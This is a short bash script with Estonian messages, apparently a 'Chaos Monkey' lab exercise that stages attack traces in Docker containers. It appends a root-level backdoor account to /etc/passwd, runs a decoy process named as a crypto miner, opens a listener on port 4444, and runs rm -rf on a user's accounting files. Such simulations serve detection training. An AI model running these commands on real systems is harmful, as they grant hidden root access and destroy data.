#!/bin/bash
echo "[!] Chaos Monkey kaynnistub"
docker exec iot-cam-1 sh -c "echo 'shadow_admin:x:0:0:root:/root:/bin/bash' >> /etc/passwd"
docker exec -d srv-app-01 sh -c "cp /bin/sleep /tmp/xmr_miner && /tmp/xmr_miner 7200 & sleep 1 && rm -f /tmp/xmr_miner"
docker exec -d kiosk-lobby sh -c "python3 -m http.server 4444 >/dev/null 2>&1 &"
docker exec ws-fin-01 sh -c "rm -rf /home/raamatupidaja/Raamatupidamine_2026/*"
echo "[+] Rynnak lopetatud"
